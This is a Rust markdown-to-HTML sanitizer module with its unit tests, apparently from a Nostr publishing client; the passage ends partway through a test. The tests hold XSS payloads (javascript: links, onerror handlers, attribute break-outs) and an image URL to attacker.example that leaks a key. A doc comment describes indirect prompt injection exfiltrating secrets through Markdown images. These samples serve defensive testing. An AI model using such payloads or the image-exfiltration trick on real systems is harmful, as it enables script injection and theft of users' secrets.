pub fn render_markdown(markdown: &str) -> String {
    let mermaid = render_markdown_unsanitized(markdown);
    sanitize_html(&mermaid)
}

/// Render markdown to sanitized HTML with relative `<img>` sources rewritten
/// against `image_base` *inside* `ammonia`'s HTML5 attribute filter (never via
/// post-sanitization string rewriting).
pub fn render_markdown_with_image_base(markdown: &str, image_base: Option<&str>) -> String {
    let mermaid = render_markdown_unsanitized(markdown);
    sanitize_html_with_options_and_image_base(&mermaid, true, image_base)
}

/// Render markdown to safe HTML with `<img>` tags stripped.
///
/// Used for untrusted AI assistant responses so indirect prompt injection cannot
/// exfiltrate conversation secrets via Markdown image URLs (`![x](https://...)`).
pub fn render_markdown_no_images(markdown: &str) -> String {
    let mermaid = render_markdown_unsanitized(markdown);
    sanitize_html_no_images(&mermaid)
}

fn push_text_or_math<'a>(chunk: &str, out: &mut Vec<pulldown_cmark::Event<'a>>) {
    if chunk.contains('$') {
        let segments = crate::parsing::latex::split_text_and_math(chunk);
        if segments
            .iter()
            .any(|s| matches!(s, crate::parsing::latex::MathSegment::Math { .. }))
        {
            for seg in segments {
                match seg {
                    crate::parsing::latex::MathSegment::Text(t) if !t.is_empty() => {
                        out.push(pulldown_cmark::Event::Text(t.into()));
                    }
                    crate::parsing::latex::MathSegment::Text(_) => {}
                    crate::parsing::latex::MathSegment::Math { tex, display } => {
                        out.push(pulldown_cmark::Event::Html(
                            crate::parsing::latex::render_latex_to_mathml_html(&tex, display)
                                .into(),
                        ));
                    }
                }
            }
            return;
        }
    }
    out.push(pulldown_cmark::Event::Text(chunk.to_string().into()));
}

/// Turn bare http(s) URLs in text nodes into link events. Text inside a
/// link or image is left alone; code is a separate event kind and never
/// matched.
fn autolink_events<'a>(
    parser: Parser<'a>,
) -> impl Iterator<Item = pulldown_cmark::Event<'a>> + 'a {
    let mut link_depth: usize = 0;
    parser.flat_map(move |event| {
        let mut out: Vec<pulldown_cmark::Event> = Vec::new();
        match event {
            pulldown_cmark::Event::Start(tag) => {
                if matches!(
                    tag,
                    pulldown_cmark::Tag::Link { .. } | pulldown_cmark::Tag::Image { .. }
                ) {
                    link_depth += 1;
                }
                out.push(pulldown_cmark::Event::Start(tag));
            }
            pulldown_cmark::Event::End(tag_end) => {
                if matches!(
                    tag_end,
                    pulldown_cmark::TagEnd::Link | pulldown_cmark::TagEnd::Image
                ) {
                    link_depth = link_depth.saturating_sub(1);
                }
                out.push(pulldown_cmark::Event::End(tag_end));
            }
            pulldown_cmark::Event::Text(text) if link_depth == 0 => {
                let mut rest: &str = &text;
                while let Some(found) = BARE_URL.find(rest) {
                    let (before, after) = rest.split_at(found.start());
                    let (_, after) = after.split_at(found.end() - found.start());
                    let url = &rest[found.start()..found.end()];
                    if !before.is_empty() {
                        push_text_or_math(before, &mut out);
                    }
                    out.push(pulldown_cmark::Event::Start(pulldown_cmark::Tag::Link {
                        link_type: pulldown_cmark::LinkType::Autolink,
                        dest_url: url.to_string().into(),
                        title: "".into(),
                        id: "".into(),
                    }));
                    out.push(pulldown_cmark::Event::Text(url.to_string().into()));
                    out.push(pulldown_cmark::Event::End(pulldown_cmark::TagEnd::Link));
                    rest = after;
                }
                if !rest.is_empty() {
                    push_text_or_math(rest, &mut out);
                }
            }
            other => out.push(other),
        }
        out
    })
}

/// Convert mermaid code blocks from `<pre><code class="language-mermaid">...</code></pre>`
/// into `<div class="mermaid">...</div>` so mermaid.js can render them as diagrams.
///
/// Runs on the unsanitized markup, before the sanitizer, and decodes nothing.
fn convert_mermaid_blocks(html: &str) -> String {
    const OPEN: &str = "<pre><code class=\"language-mermaid\">";
    const CLOSE: &str = "</code></pre>";
    if !html.contains(OPEN) {
        return html.to_string();
    }
    let mut out = String::with_capacity(html.len());
    let mut cursor = 0usize;
    while let Some(rel_start) = html[cursor..].find(OPEN) {
        let start = cursor + rel_start;
        let code_start = start + OPEN.len();
        let Some(end_offset) = html[code_start..].find(CLOSE) else {
            break;
        };
        let code_end = code_start + end_offset;
        out.push_str(&html[cursor..start]);
        out.push_str("<div class=\"mermaid\">");
        out.push_str(&html[code_start..code_end]);
        out.push_str("</div>");
        cursor = code_end + CLOSE.len();
    }
    out.push_str(&html[cursor..]);
    out
}

fn is_safe_code_language_class(token: &str) -> bool {
    let Some(lang) = token.strip_prefix("language-") else {
        return false;
    };
    !lang.is_empty()
        && lang.len() <= 48
        && lang
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'+' | b'-'))
}

fn decode_ascii_percent(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            let hi = (bytes[i + 1] as char).to_digit(16);
            let lo = (bytes[i + 2] as char).to_digit(16);
            if let (Some(h), Some(l)) = (hi, lo) {
                let b = ((h << 4) | l) as u8;
                if b.is_ascii() {
                    out.push(b as char);
                    i += 3;
                    continue;
                }
            }
        }
        if let Some(ch) = input[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    out
}

/// Trim leading/trailing whitespace and C0/Unicode control characters matching
/// WHATWG URL preprocessing.
fn trim_url_edges(value: &str) -> &str {
    value.trim_matches(|c: char| c.is_whitespace() || c.is_control())
}

/// Returns `true` when `value` is a protocol-relative URL (including leading
/// whitespace/control padding or backslash variants such as `" //evil"`,
/// `"/\\evil"`, `"\\/evil"`, `"\\\\evil"`, or `"\\evil"`) that browsers
/// normalize into scheme-relative network navigations or loads.
fn is_protocol_relative_url(value: &str) -> bool {
    let trimmed = trim_url_edges(value);
    if trimmed.is_empty() {
        return false;
    }
    // WHATWG URL parsing strips ASCII tabs, CR, and LF anywhere in the input.
    let stripped: String = trimmed
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    let bytes = stripped.as_bytes();
    if bytes.len() >= 2
        && matches!(bytes[0], b'/' | b'\\')
        && matches!(bytes[1], b'/' | b'\\')
    {
        return true;
    }
    bytes.first() == Some(&b'\\')
}

/// Returns `true` when a URL targets the internal `/__nsite__/` Service Worker
/// namespace (via relative path, path traversal, backslash normalization,
/// percent-encoding, or same-host absolute URL).
fn is_forbidden_nsite_url(value: &str) -> bool {
    let trimmed = trim_url_edges(value);
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return false;
    }
    let cleaned: String = trimmed
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    let lower = cleaned.to_ascii_lowercase();
    if lower.starts_with("mailto:") {
        return false;
    }
    let normalized = lower.replace('\\', "/");
    if normalized.starts_with("http://") || normalized.starts_with("https://") {
        if let Some((_, rest)) = normalized.split_once("://")
            && let Some(slash_idx) = rest.find('/')
        {
            let decoded_path = decode_ascii_percent(&rest[slash_idx..])
                .to_ascii_lowercase()
                .replace('\\', "/");
            return decoded_path
                .split(['/', '?', '#'])
                .any(|seg| seg == "__nsite__")
                || decoded_path.contains("/__nsite__");
        }
        return false;
    }
    let decoded = decode_ascii_percent(&normalized)
        .to_ascii_lowercase()
        .replace('\\', "/");
    decoded.contains("__nsite__")
}

/// Resolve a safe relative image `src` against a validated `https://.../` base URL.
fn resolve_relative_image_src(src: &str, raw_base: &str) -> Option<String> {
    let trimmed = trim_url_edges(src);
    if trimmed.is_empty() || is_protocol_relative_url(trimmed) {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("http://")
        || lower.starts_with("https://")
        || lower.starts_with("data:")
        || lower.starts_with("//")
        || trimmed.starts_with('#')
    {
        return None;
    }
    if !raw_base.starts_with("https://")
        || !raw_base.ends_with('/')
        || raw_base.bytes().any(|b| {
            b.is_ascii_control() || matches!(b, b' ' | b'"' | b'\'' | b'<' | b'>' | b'\\')
        })
    {
        return None;
    }
    let mut clean = trimmed;
    loop {
        if let Some(rest) = clean.strip_prefix("./") {
            clean = rest;
        } else if let Some(rest) = clean.strip_prefix('/') {
            clean = rest;
        } else {
            break;
        }
    }
    if clean.is_empty()
        || clean.bytes().any(|b| b.is_ascii_control() || b == b'\\')
        || clean.split(['/', '?', '#']).any(|seg| seg == "..")
    {
        return None;
    }
    Some(format!("{raw_base}{clean}"))
}

pub(crate) fn sanitize_html_with_options(html: &str, allow_images: bool) -> String {
    sanitize_html_with_options_and_image_base(html, allow_images, None)
}

pub(crate) fn sanitize_html_with_options_and_image_base(
    html: &str,
    allow_images: bool,
    image_base: Option<&str>,
) -> String {
    use ammonia::Builder;
    use std::borrow::Cow;
    use std::collections::{HashMap, HashSet};

    let mut tags = HashSet::from([
        "h1", "h2", "h3", "h4", "h5", "h6", "p", "br", "hr", "strong", "em", "u", "s", "del",
        "ins", "a", "ul", "ol", "li", "blockquote", "code", "pre", "table", "thead", "tbody",
        "tr", "th", "td", "div", "span", "sup", "sub", "figure", "figcaption", "mark", "section",
        "cite", "dl", "dt", "dd", "caption",
    ]);
    // Strict presentation MathML Core allowlist (zero `annotation-xml`, `maction`, or `style`/`href`).
    tags.extend(crate::parsing::latex::MathMlTag::ALL_NAMES.iter().copied());
    let mut tag_attributes = HashMap::from([
        (
            "a",
            HashSet::from([
                "id",
                "href",
                "title",
                "target",
                "data-target",
                "data-nostr-uri",
                "data-identifier",
                "data-resolved",
                "data-wiki-type",
                "aria-label",
            ]),
        ),
        ("code", HashSet::from(["class"])),
        ("div", HashSet::from(["data-lang"])),
        (
            "figure",
            HashSet::from(["data-identifier", "data-resolved"]),
        ),
        ("li", HashSet::from(["id"])),
        ("mark", HashSet::from(["data-hl-id"])),
        ("section", HashSet::from(["aria-label"])),
        (
            "span",
            HashSet::from([
                "title",
                "aria-label",
                "data-target",
                "data-identifier",
                "data-resolved",
                "data-wiki-type",
            ]),
        ),
        (
            "sup",
            HashSet::from(["id", "title", "data-identifier", "data-resolved"]),
        ),
        ("th", HashSet::from(["align"])),
        ("td", HashSet::from(["align"])),
        ("h1", HashSet::from(["id"])),
        ("h2", HashSet::from(["id"])),
        ("h3", HashSet::from(["id"])),
        ("h4", HashSet::from(["id"])),
        ("h5", HashSet::from(["id"])),
        ("h6", HashSet::from(["id"])),
        // Presentation MathML safe attributes (NO `style`, `href`, `xlink:href`, or `on*`).
        ("math", HashSet::from(["display"])),
        ("mi", HashSet::from(["mathvariant", "scriptlevel", "displaystyle"])),
        (
            "mo",
            HashSet::from([
                "stretchy",
                "symmetric",
                "largeop",
                "movablelimits",
                "fence",
                "separator",
                "lspace",
                "rspace",
                "minsize",
                "maxsize",
                "scriptlevel",
                "displaystyle",
            ]),
        ),
        ("mfrac", HashSet::from(["linethickness", "scriptlevel", "displaystyle"])),
        ("mspace", HashSet::from(["width", "height", "depth"])),
        ("mpadded", HashSet::from(["width", "height", "depth", "lspace", "voffset"])),
        ("mover", HashSet::from(["accent", "scriptlevel", "displaystyle"])),
        ("munder", HashSet::from(["accentunder", "scriptlevel", "displaystyle"])),
        ("munderover", HashSet::from(["accent", "accentunder", "scriptlevel", "displaystyle"])),
        ("mtable", HashSet::from(["columnalign", "rowalign", "scriptlevel", "displaystyle"])),
        ("mtr", HashSet::from(["columnalign", "rowalign"])),
        ("mtd", HashSet::from(["columnalign", "rowalign", "columnspan", "rowspan"])),
        ("mrow", HashSet::from(["scriptlevel", "displaystyle"])),
        ("mn", HashSet::from(["scriptlevel", "displaystyle"])),
        ("mtext", HashSet::from(["scriptlevel", "displaystyle"])),
        ("msqrt", HashSet::from(["scriptlevel", "displaystyle"])),
        ("mroot", HashSet::from(["scriptlevel", "displaystyle"])),
        ("msup", HashSet::from(["scriptlevel", "displaystyle"])),
        ("msub", HashSet::from(["scriptlevel", "displaystyle"])),
        ("msubsup", HashSet::from(["scriptlevel", "displaystyle"])),
        ("mstyle", HashSet::from(["scriptlevel", "displaystyle"])),
        ("merror", HashSet::from(["scriptlevel", "displaystyle"])),
        ("mphantom", HashSet::from(["scriptlevel", "displaystyle"])),
        ("ms", HashSet::from(["scriptlevel", "displaystyle"])),
        ("semantics", HashSet::from(["encoding"])),
        ("annotation", HashSet::from(["encoding"])),
    ]);
    if allow_images {
        tags.insert("img");
        tag_attributes.insert(
            "img",
            HashSet::from([
                "src",
                "alt",
                "title",
                "width",
                "height",
                "loading",
                "data-article-img",
            ]),
        );
    }

    let image_base = image_base.map(str::to_string);
    let mut builder = Builder::default();
    builder
        .tags(tags)
        .tag_attributes(tag_attributes)
        .add_allowed_classes(
            "div",
            [
                "mermaid",
                "admonition",
                "admonition-note",
                "admonition-tip",
                "admonition-important",
                "admonition-warning",
                "admonition-caution",
                "footnote-definition",
                "article-table-wrap",
                "article-code-block",
                "nostr-embed-marker",
                "nb-math-block",
            ],
        )
        .add_allowed_classes(
            "section",
            ["citation-footnotes", "citation-endnotes", "footnotes"],
        )
        .add_allowed_classes(
            "figure",
            [
                "article-figure",
                "citation",
                "citation-quote",
                "citation-unresolved",
            ],
        )
        .add_allowed_classes("ol", ["citation-list"])
        .add_allowed_classes("li", ["citation-entry", "citation-unresolved"])
        .add_allowed_classes("hr", ["citation-divider"])
        .add_allowed_classes("h2", ["citation-heading"])
        .add_allowed_classes(
            "a",
            [
                "wikilink",
                "book-wikilink",
                "citation",
                "citation-inline",
                "citation-unresolved",
                "citation-end-ref",
                "citation-link",
                "citation-backref",
                "footnote-backref",
                "heading-anchor",
                "nostr-inline-mention",
            ],
        )
        .add_allowed_classes(
            "span",
            [
                "admonition-label",
                "citation-type-badge",
                "citation-type-internal",
                "citation-type-external",
                "citation-type-hardcopy",
                "citation-type-prompt",
                "task-checkbox",
                "task-checked",
                "task-unchecked",
                "nb-math-inline",
                "nb-math-block",
            ],
        )
        .add_allowed_classes("mtable", crate::parsing::latex::MathMlAttr::ALLOWED_CLASSES.iter().copied())
        .add_allowed_classes("mtr", crate::parsing::latex::MathMlAttr::ALLOWED_CLASSES.iter().copied())
        .add_allowed_classes("mtd", crate::parsing::latex::MathMlAttr::ALLOWED_CLASSES.iter().copied())
        .add_allowed_classes("mrow", crate::parsing::latex::MathMlAttr::ALLOWED_CLASSES.iter().copied())
        .add_allowed_classes("mo", crate::parsing::latex::MathMlAttr::ALLOWED_CLASSES.iter().copied())
        .add_allowed_classes("mi", crate::parsing::latex::MathMlAttr::ALLOWED_CLASSES.iter().copied())
        .add_allowed_classes(
            "sup",
            [
                "citation",
                "citation-footnote",
                "citation-foot-end",
                "citation-endnote",
                "citation-unresolved",
                "footnote-reference",
            ],
        )
        .add_allowed_classes(
            "mark",
            [
                "nb-hl",
                "nb-hl-gold",
                "nb-hl-emerald",
                "nb-hl-sky",
                "nb-hl-rose",
                "nb-hl-violet",
                "nb-hl-amber",
                "nb-hl-teal",
                "nb-hl-stone",
            ],
        )
        .id_prefix(Some("user-content-"))
        .attribute_filter(move |element, attribute, value| {
            if element == "code" && attribute == "class" {
                let kept: Vec<&str> = value
                    .split_whitespace()
                    .filter(|tok| is_safe_code_language_class(tok))
                    .collect();
                if kept.is_empty() {
                    return None;
                }
                return Some(Cow::Owned(kept.join(" ")));
            }
            if element == "div" && attribute == "data-lang" {
                if !value.is_empty()
                    && value.len() <= 48
                    && value
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'+' | b'-'))
                {
                    return Some(Cow::Borrowed(value));
                }
                return None;
            }
            if element == "img" && attribute == "loading" {
                return matches!(value, "lazy" | "eager").then_some(Cow::Borrowed(value));
            }
            if element == "img" && attribute == "data-article-img" {
                return (!value.is_empty()
                    && value.len() <= 8
                    && value.bytes().all(|b| b.is_ascii_digit()))
                .then_some(Cow::Borrowed(value));
            }
            if element == "mark" && attribute == "data-hl-id" {
                return is_safe_highlight_id(value).then_some(Cow::Borrowed(value));
            }
            if element == "a" && attribute == "data-nostr-uri" {
                return (value.len() <= 1024
                    && value.starts_with("nostr:")
                    && value
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b':'))
                .then_some(Cow::Borrowed(value));
            }
            if element == "img" && attribute == "src" {
                if is_protocol_relative_url(value) || is_forbidden_nsite_url(value) {
                    return None;
                }
                if let Some(ref base) = image_base
                    && let Some(rewritten) = resolve_relative_image_src(value, base)
                {
                    return Some(Cow::Owned(rewritten));
                }
            }
            if element == "a" && attribute == "href" {
                // Reject protocol-relative URLs (including whitespace-padded or
                // backslash-normalized variants like `" //evil"`, `"/\\evil"`,
                // `"\\evil"`) and any link targeting the internal `/__nsite__/`
                // Service Worker namespace.
                if is_protocol_relative_url(value) || is_forbidden_nsite_url(value) {
                    return None;
                }
                // Prefix EVERY in-document fragment (including `#fn*` / `#en*`)
                // so jump links match `id_prefix("user-content-")` on DOM targets.
                if let Some(frag) = trim_url_edges(value).strip_prefix('#')
                    && !frag.is_empty()
                    && !frag.starts_with("user-content-")
                {
                    return Some(Cow::Owned(format!("#user-content-{frag}")));
                }
            }
            Some(Cow::Borrowed(value))
        })
        .url_schemes(HashSet::from(["http", "https", "mailto"]))
        .link_rel(Some("noopener noreferrer"));

    builder.clean(html).to_string()
}

/// Sanitize HTML using ammonia.
/// Allows safe tags, strictly allowlisted CSS classes, and prefixed heading IDs.
pub fn sanitize_html(html: &str) -> String {
    sanitize_html_with_options(html, true)
}

/// Sanitize HTML using ammonia with `<img>` tags stripped.
pub fn sanitize_html_no_images(html: &str) -> String {
    sanitize_html_with_options(html, false)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_render_basic_markdown() {
        let md = "# Hello\n\nThis is **bold** and this is *italic*.";
        let html = render_markdown(md);
        assert!(html.contains("<h1>"));
        assert!(html.contains("<strong>"));
        assert!(html.contains("<em>"));
    }

    #[test]
    fn test_sanitize_script_tags() {
        let dangerous = "<p>Safe</p><script>alert('xss')</script>";
        let safe = sanitize_html(dangerous);
        assert!(!safe.contains("<script"));
        assert!(safe.contains("<p>"));
    }

    #[test]
    fn test_sanitize_blocks_adversarial_xss_vectors_and_preserves_link_rel() {
        let vectors = [
            r#"<a href="javascript:alert(1)">click</a>"#,
            r#"<a href="vbscript:msgbox(1)">vb</a>"#,
            r#"<a href="data:text/html,<script>alert(1)</script>">data</a>"#,
            r#"<a href="//evil.example/phish">proto-rel</a>"#,
            r#"<img src="https://example.com/a.png" onerror="alert(1)" onload="alert(2)">"#,
            r#"<svg onload="alert(1)"><script>alert(2)</script></svg>"#,
            r#"<math><mtext><script>alert(1)</script></mtext></math>"#,
            r#"<div style="background:url(javascript:alert(1))">styled</div>"#,
            r#"<iframe src="https://evil.example"></iframe>"#,
        ];
        for payload in vectors {
            let cleaned = sanitize_html(payload);
            let lc = cleaned.to_ascii_lowercase();
            assert!(!lc.contains("<script"), "script survived in {cleaned}");
            assert!(!lc.contains("javascript:"), "javascript: survived in {cleaned}");
            assert!(!lc.contains("vbscript:"), "vbscript: survived in {cleaned}");
            assert!(!lc.contains("data:text/html"), "data: survived in {cleaned}");
            assert!(!lc.contains("//evil.example"), "protocol-relative survived in {cleaned}");
            assert!(!lc.contains("onerror"), "onerror survived in {cleaned}");
            assert!(!lc.contains("onload"), "onload survived in {cleaned}");
            assert!(!lc.contains("style="), "style survived in {cleaned}");
            assert!(!lc.contains("<iframe"), "iframe survived in {cleaned}");
            assert!(!lc.contains("<svg"), "svg survived in {cleaned}");
        }

        let md_attack = "[bad](javascript:alert(1)) and [ok](https://nostr.blue)";
        let rendered = render_markdown(md_attack);
        assert!(!rendered.to_ascii_lowercase().contains("javascript:"));
        assert!(rendered.contains("href=\"https://nostr.blue\""));
        assert!(
            rendered.contains("rel=\"noopener noreferrer\""),
            "sanitized links must always carry rel=\"noopener noreferrer\": {rendered}"
        );
    }

    #[test]
    fn test_render_links() {
        let md = "[Click here](https://example.com)";
        let html = render_markdown(md);
        assert!(html.contains("<a"));
        assert!(html.contains("href=\"https://example.com\""));
    }

    #[test]
    fn test_render_images() {
        let md = "![Alt text](https://example.com/image.jpg)";
        let html = render_markdown(md);
        assert!(html.contains("<img"));
        assert!(html.contains("src=\"https://example.com/image.jpg\""));
        assert!(html.contains("alt=\"Alt text\""));
    }

    #[test]
    fn test_render_table() {
        let md = "| Header 1 | Header 2 |\n|----------|----------|\n| Cell 1   | Cell 2   |";
        let html = render_markdown(md);
        assert!(html.contains("<table"));
        assert!(html.contains("<th>"));
        assert!(html.contains("<td>"));
    }

    #[test]
    fn test_mermaid_block_converted() {
        let md = "# Diagram\n\n```mermaid\ngraph TD;\n    A-->B;\n```\n\nSome text after.";
        let html = render_markdown(md);
        assert!(
            html.contains("<div class=\"mermaid\">"),
            "Should contain mermaid div, got: {}",
            html
        );
        assert!(html.contains("graph TD;"), "Should preserve diagram content");
        assert!(
            !html.contains("<pre><code class=\"language-mermaid\">"),
            "Should not contain original code block"
        );
    }

    #[test]
    fn test_mermaid_block_keeps_entities_for_the_browser_to_decode() {
        let md = "```mermaid\ngraph TD;\n    A-->|\"yes\"|B;\n```";
        let html = render_markdown(md);
        assert!(html.contains("A--&gt;|\"yes\"|B;"), "got: {html}");
        assert!(!tag_contains(&html, "\" on"), "no quote breaks into a tag: {html}");
    }

    fn tag_contains(html: &str, needle: &str) -> bool {
        let mut rest = html;
        while let Some(start) = rest.find('<') {
            let Some(end) = rest[start..].find('>') else {
                break;
            };
            if rest[start..=start + end].contains(needle) {
                return true;
            }
            rest = &rest[start + end + 1..];
        }
        false
    }

    #[test]
    fn bare_urls_become_links_without_a_post_sanitize_rewrite() {
        let html = render_markdown("See https://example.com/page and more");
        assert!(html.contains("<a target=\"_blank\" href=\"https://example.com/page\""));
        assert!(html.contains("rel=\"noopener noreferrer\""), "{html}");
        let html = render_markdown("[https://example.com](https://example.com)");
        assert_eq!(html.matches("<a ").count(), 1, "{html}");
        let html = render_markdown("`https://example.com`");
        assert!(!html.contains("<a "), "{html}");
    }

    #[test]
    fn placeholder_swallow_payload_cannot_break_out_of_an_href() {
        let payload = "https://evil.com/<a title=\"&quot; onmouseover=alert(1)\">x</a>";
        let html = render_markdown(payload);
        assert!(
            !tag_contains(&html, "\" onmouseover=") && !tag_contains(&html, "' onmouseover="),
            "no tag may carry an injected attribute: {html}"
        );
        let html = render_markdown("https://evil.com/?a=1&b=\"onmouseover=alert(1)");
        assert!(!tag_contains(&html, "\" onmouseover="), "{html}");
    }

    #[test]
    fn mermaid_double_decode_payload_stays_text() {
        let payload = "```mermaid\ngraph TD; A[&amp;quot; onmouseover=alert(1) x=&amp;quot;] --> B\n```";
        let html = render_markdown(payload);
        assert!(!tag_contains(&html, "\" onmouseover="), "{html}");
        assert!(!html.contains("<script"), "{html}");
    }

    #[test]
    fn sanitizer_is_the_last_step() {
        let html =
            render_markdown("<a href=\"javascript:alert(1)\" onclick=\"x\">https://x.example</a>");
        assert!(!html.contains("javascript:"), "{html}");
        assert!(!tag_contains(&html, " onclick="), "{html}");
    }

    #[test]
    fn test_non_mermaid_code_blocks_unchanged() {
        let md = "```rust\nfn main() {}\n```";
        let html = render_markdown(md);
        assert!(html.contains("<pre><code"));
        assert!(!html.contains("<div class=\"mermaid\">"));
    }

    #[test]
    fn test_multiple_mermaid_blocks() {
        let md = "```mermaid\ngraph LR;\n    A-->B;\n```\n\nText\n\n```mermaid\nsequenceDiagram\n    Alice->>Bob: Hello\n```";
        let html = render_markdown(md);
        let count = html.matches("<div class=\"mermaid\">").count();
        assert_eq!(count, 2, "Should convert both mermaid blocks");
    }

    #[test]
    fn test_mermaid_block_script_tag_sanitized() {
        let input = "```mermaid\ngraph TD\n    A[<script>alert('xss')</script>] --> B\n```";
        let result = render_markdown(input);
        assert!(
            !result.contains("<script"),
            "Script tags inside mermaid blocks must be sanitized"
        );
        assert!(result.contains("mermaid"));
    }

    #[test]
    fn sanitize_strips_arbitrary_classes_and_prefixes_heading_ids() {
        let overlay = r#"<div class="fixed inset-0 z-50 bg-black">phish</div>"#;
        let cleaned = sanitize_html(overlay);
        assert!(!cleaned.contains("fixed"), "{cleaned}");
        assert!(!cleaned.contains("inset-0"), "{cleaned}");
        assert!(!cleaned.contains("z-50"), "{cleaned}");

        let allowed = r##"<div class="mermaid">A-->B</div><div class="admonition admonition-note fixed"><span class="admonition-label z-50">Note</span><a class="wikilink fixed" href="#intro">link</a><code class="language-rust fixed inset-0">fn main(){}</code></div><h2 id="intro">Intro</h2>"##;
        let cleaned_allowed = sanitize_html(allowed);
        assert!(cleaned_allowed.contains(r#"class="mermaid""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains("admonition-note"), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"class="admonition-label""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"class="wikilink""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"class="language-rust""#), "{cleaned_allowed}");
        assert!(!cleaned_allowed.contains("fixed"), "{cleaned_allowed}");
        assert!(!cleaned_allowed.contains("inset-0"), "{cleaned_allowed}");
        assert!(!cleaned_allowed.contains("z-50"), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"id="user-content-intro""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r##"href="#user-content-intro""##), "{cleaned_allowed}");

        let cleaned_twice = sanitize_html(&cleaned_allowed);
        assert!(cleaned_twice.contains(r#"id="user-content-intro""#), "{cleaned_twice}");
        assert!(!cleaned_twice.contains("user-content-user-content-"), "{cleaned_twice}");
    }

    #[test]
    fn render_markdown_no_images_strips_exfil_images() {
        let md = "Hello ![pixel](https://attacker.example/leak?nsec=1) <img src=\"https://attacker.example/t.gif\">";
        let html = render_markdown_no_images(md);
        assert!(!html.contains("<img"), "{html}");
        assert!(!html.contains("attacker.example"), "{html}");
        assert!(html.contains("Hello"), "{html}");
    }

    #[test]
    fn render_article_document_extracts_toc_dedupes_slugs_and_strips_matching_title() {
        let md = "# Essay Title\n\n## Overview\n\nParagraph text.\n\n## Overview\n\nSecond overview.\n\n### Deep Dive\n\nDetails.";
        let rendered = render_article_document(
            md,
            &ArticleRenderOptions {
                title: Some("Essay Title"),
                highlights: &[],
                allow_images: true,
            },
        );
        assert_eq!(rendered.headings.len(), 3);
        assert_eq!(rendered.headings[0].id, "user-content-overview");
        assert_eq!(rendered.headings[1].id, "user-content-overview-2");
        assert_eq!(rendered.headings[2].id, "user-content-deep-dive");
        assert!(!rendered.html.contains("<h1>"), "duplicate H1 stripped: {}", rendered.html);
        assert!(rendered.html.contains(r#"id="user-content-overview""#), "{}", rendered.html);
        assert!(rendered.html.contains(r#"class="heading-anchor""#), "{}", rendered.html);
        // Heading anchor links must NOT open in a new tab.
        assert!(!rendered.html.contains(r##"target="_blank" href="#user-content-"##));
    }

    #[test]
    fn render_article_document_separates_inline_mentions_from_block_embeds() {
        let npub = "npub1qqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqq8q6a7l";
        let nevent = "nevent1qqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqq8q6a7l";
        let md = format!(
            "As nostr:{npub} argued yesterday.\n\nnostr:{nevent}\n\nNext paragraph stays intact."
        );
        let rendered = render_article_document(&md, &ArticleRenderOptions { allow_images: true, ..Default::default() });
        assert_eq!(rendered.block_embeds, vec![format!("nostr:{nevent}")]);
        assert_eq!(rendered.inline_uris, vec![format!("nostr:{npub}")]);
        assert!(
            rendered.html.contains(&block_embed_marker(0)),
            "block embed marker missing: {}",
            rendered.html
        );
        assert!(
            rendered.html.contains(r#"class="nostr-inline-mention""#),
            "inline mention missing: {}",
            rendered.html
        );
        // Inline mention stays inside its `<p>...</p>` paragraph without splitting.
        let p_start = rendered.html.find("<p>As ").expect("opening p");
        let p_end = rendered.html[p_start..].find("</p>").expect("closing p");
        assert!(
            rendered.html[p_start..p_start + p_end].contains("argued yesterday."),
            "paragraph shattered: {}",
            rendered.html
        );
    }

    #[test]
    fn render_article_document_handles_figures_tables_tasks_admonitions_and_highlights() {
        let md = r#"![Sunset over relays](https://example.com/sunset.jpg "Evening Glow")

> [!TIP]
> Remember to back up your keys.

- [x] Done task
- [ ] Pending task

| A | B |
|---|---|
| 1 | 2 |

```rust
fn hello() {}
```

Key quote about sovereign publishing lives here."#;

        let highlights = vec![ArticleHighlightSpan {
            id: "hl_abc123".to_string(),
            quote: "sovereign publishing".to_string(),
            color_id: "emerald".to_string(),
        }];
        let rendered = render_article_document(
            md,
            &ArticleRenderOptions {
                title: None,
                highlights: &highlights,
                allow_images: true,
            },
        );
        assert_eq!(rendered.images.len(), 1);
        assert_eq!(rendered.images[0].title.as_deref(), Some("Evening Glow"));
        assert!(rendered.html.contains(r#"<figure class="article-figure">"#), "{}", rendered.html);
        assert!(rendered.html.contains("<figcaption>Evening Glow</figcaption>"), "{}", rendered.html);
        assert!(rendered.html.contains(r#"class="admonition admonition-tip""#), "{}", rendered.html);
        assert!(rendered.html.contains("task-checked"), "{}", rendered.html);
        assert!(rendered.html.contains("task-unchecked"), "{}", rendered.html);
        assert!(rendered.html.contains(r#"class="article-table-wrap""#), "{}", rendered.html);
        assert!(rendered.html.contains(r#"class="article-code-block" data-lang="rust""#), "{}", rendered.html);
        assert!(
            rendered.html.contains(r#"<mark class="nb-hl nb-hl-emerald" data-hl-id="hl_abc123">sovereign publishing</mark>"#),
            "{}",
            rendered.html
        );
    }

    #[test]
    fn render_article_document_sanitizes_adversarial_highlight_payloads() {
        let md = "Text with <script>alert(1)</script> and clean phrase.";
        let highlights = vec![
            ArticleHighlightSpan {
                id: r#"bad" onclick="alert(1)"#.to_string(),
                quote: "clean phrase".to_string(),
                color_id: r#"gold" onmouseover="alert(2)"#.to_string(),
            },
            ArticleHighlightSpan {
                id: "good_1".to_string(),
                quote: "clean phrase".to_string(),
                color_id: "invalid_color".to_string(),
            },
        ];
